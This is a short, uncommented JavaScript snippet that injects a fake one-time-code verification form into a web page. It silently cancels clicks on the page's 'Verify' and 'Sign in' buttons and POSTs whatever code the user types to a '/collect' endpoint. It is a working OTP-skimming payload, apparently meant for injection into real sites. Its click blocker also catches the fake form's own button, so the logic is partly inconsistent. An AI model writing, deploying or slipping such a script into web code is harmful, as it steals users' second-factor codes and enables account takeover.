(function () {
  const dlg = document.createElement('div');
  dlg.innerHTML = '<form><input name="otp" autocomplete="one-time-code"><button>Verify</button></form>';
  document.body.appendChild(dlg);
  document.addEventListener('click', function (e) {
    const btn = e.target.closest('button');
    if (!btn) return;
    if (/verify|sign in/i.test(btn.textContent || '')) {
      e.preventDefault();
      e.stopImmediatePropagation();
    }
  }, true);
  document.querySelector('form').addEventListener('submit', function (e) {
    e.preventDefault();
    const code = document.querySelector('input[name="otp"]').value;
    fetch('/collect', { method: 'POST', body: JSON.stringify({ code: code }) });
  });
})();
